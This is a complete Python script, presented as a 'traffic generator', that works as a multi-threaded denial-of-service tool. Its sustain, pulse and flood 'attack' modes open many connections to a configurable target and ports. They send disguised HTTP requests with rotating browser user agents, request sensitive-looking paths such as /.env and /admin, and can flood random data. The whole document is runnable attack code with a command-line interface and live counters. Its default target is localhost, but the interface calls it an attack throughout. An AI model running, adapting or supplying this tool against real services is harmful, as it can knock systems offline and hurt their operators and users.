import socket
import threading
import time
import random
import argparse
import sys
from concurrent.futures import ThreadPoolExecutor

# --- Configuration & Constants ---
DEFAULT_TARGET = "127.0.0.1"
DEFAULT_PORTS = [8000, 3000, 8080]
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.114 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/92.0.4515.107 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 14_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0 Mobile/15E148 Safari/604.1"
]

PATHS = [
    "/", "/api/v1/data", "/api/v1/status", "/login", "/dashboard",
    "/static/css/main.css", "/static/js/app.js", "/images/logo.png",
    "/admin", "/config", "/.env"
]

METHODS = ["GET", "POST", "HEAD"]

# Stats
stats = {
    "sent": 0,
    "errors": 0,
    "active_threads": 0,
    "lock": threading.Lock()
}

def update_stats(sent=0, errors=0):
    with stats["lock"]:
        stats["sent"] += sent
        stats["errors"] += errors

def get_random_headers():
    return {
        "User-Agent": random.choice(USER_AGENTS),
        "Accept": "*/*",
        "Connection": "keep-alive"
    }

def generate_random_data(size=1024):
    """Generates random bytes to simulate data payload."""
    return random.randbytes(size)

def send_http_request(sock, host, port):
    """Sends a valid HTTP request with randomized path and method."""
    headers = get_random_headers()
    method = random.choice(METHODS)
    path = random.choice(PATHS)
    
    # Use HEAD for efficiency unless flooding
    if method == "HEAD":
        request = f"HEAD {path} HTTP/1.1\r\nHost: {host}:{port}\r\n"
    else:
        request = f"{method} {path} HTTP/1.1\r\nHost: {host}:{port}\r\n"
        
    for k, v in headers.items():
        request += f"{k}: {v}\r\n"
    
    if method == "POST":
        body = generate_random_data(random.randint(10, 100)).decode('latin-1')
        request += f"Content-Length: {len(body)}\r\n\r\n{body}"
    else:
        request += "\r\n"

    try:
        sock.sendall(request.encode())
        return True
    except Exception:
        return False

def attack_sustain(target, port, duration, data_flood):
    """
    sustained mode: maintain open connections with periodic keep-alive requests.
    """
    start_time = time.time()
    
    while time.time() - start_time < duration:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(5)
            s.connect((target, port))
            
            # Connection Established loop
            while time.time() - start_time < duration:
                # Target HTTP ports specifically
                if port in [80, 8080, 3000, 5000, 8000]:
                    if send_http_request(s, target, port):
                        update_stats(sent=1)
                    else:
                        break # Reconnect on failure
                else:
                    try:
                        s.send(generate_random_data(128))
                        update_stats(sent=1)
                    except:
                        break

                if data_flood:
                     time.sleep(random.uniform(0.05, 0.2))
                else:
                     time.sleep(random.uniform(0.5, 1.5)) # Realistic user interval

            s.close()
            
        except Exception:
            update_stats(errors=1)
            time.sleep(1) # Backoff before retry

def attack_pulse(target, port, duration, data_flood):
    """
    pulse mode: rapid connect/close/wait cycles.
    """
    end_time = time.time() + duration
    while time.time() < end_time:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(2)
            s.connect((target, port))
            
            if port in [80, 8080, 3000, 5000, 8000]:
                if send_http_request(s, target, port):
                     update_stats(sent=1)
            else:
                if data_flood:
                    s.send(generate_random_data(512))
                    update_stats(sent=1)
            
            s.close()
            time.sleep(random.uniform(0.1, 0.5)) 
        except Exception:
             update_stats(errors=1)
             time.sleep(0.5)

def attack_flood(target, port, duration, data_flood):
    """
    flood mode: Maximum connection spam.
    """
    end_time = time.time() + duration
    while time.time() < end_time:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1)
            s.connect((target, port))
            
            if port in [80, 8080, 3000, 5000, 8000]:
                 if send_http_request(s, target, port):
                     update_stats(sent=1)
            else:
                if data_flood:
                    s.send(generate_random_data(256))
                    update_stats(sent=1)
            
            s.close()
        except Exception:
             update_stats(errors=1)
             time.sleep(0.01)

def worker(target, port, mode, duration, data_flood):
    with stats["lock"]:
        stats["active_threads"] += 1
        
    try:
        if mode == "sustain":
            attack_sustain(target, port, duration, data_flood)
        elif mode == "pulse":
            attack_pulse(target, port, duration, data_flood)
        elif mode == "flood":
            attack_flood(target, port, duration, data_flood)
    finally:
        with stats["lock"]:
            stats["active_threads"] -= 1

def main():
    parser = argparse.ArgumentParser(description="Advanced Real-Time Traffic Generator (Refined)")
    parser.add_argument("--target", default=DEFAULT_TARGET, help="Target IP address")
    parser.add_argument("--ports", type=int, nargs='+', default=DEFAULT_PORTS, help="Target ports (space separated)")
    parser.add_argument("--threads", type=int, default=50, help="Number of concurrent threads")
    parser.add_argument("--mode", choices=["sustain", "pulse", "flood"], default="sustain", help="Attack mode")
    parser.add_argument("--data-flood", action="store_true", help="Send random data payload")
    parser.add_argument("--duration", type=int, default=30, help="Duration of attack (seconds)")

    args = parser.parse_args()

    print(f"\n🚀 STARTING ADVANCED TRAFFIC GENERATOR (REFINED)")
    print(f"🎯 Target: {args.target}")
    print(f"🔌 Ports: {args.ports}")
    print(f"⚡ Threads: {args.threads}")
    print(f"🔥 Mode: {args.mode.upper()}")
    print(f"📦 Data Flood: {'ENABLED' if args.data_flood else 'DISABLED'}")
    print(f"⏱️  Duration: {args.duration}s\n")

    start_time = time.time()
    
    with ThreadPoolExecutor(max_workers=args.threads) as executor:
        futures = []
        for _ in range(args.threads):
            port = random.choice(args.ports)
            futures.append(executor.submit(worker, args.target, port, args.mode, args.duration, args.data_flood))
        
        print("Attack started...")
        try:
            while any(f.running() for f in futures):
                elapsed = int(time.time() - start_time)
                
                with stats["lock"]:
                    s = stats["sent"]
                    e = stats["errors"]
                    a = stats["active_threads"]
                
                sys.stdout.write(f"\r⏳ {elapsed}s / {args.duration}s | 📤 Sent: {s} | ❌ Errors: {e} | 🧵 Active: {a}   ")
                sys.stdout.flush()
                time.sleep(0.5)
        except KeyboardInterrupt:
             print("\n🛑 Stop signal received. Exiting...")
             executor.shutdown(wait=False, cancel_futures=True)

    print(f"\n\n✅ Attack Completed.")

if __name__ == "__main__":
    main()
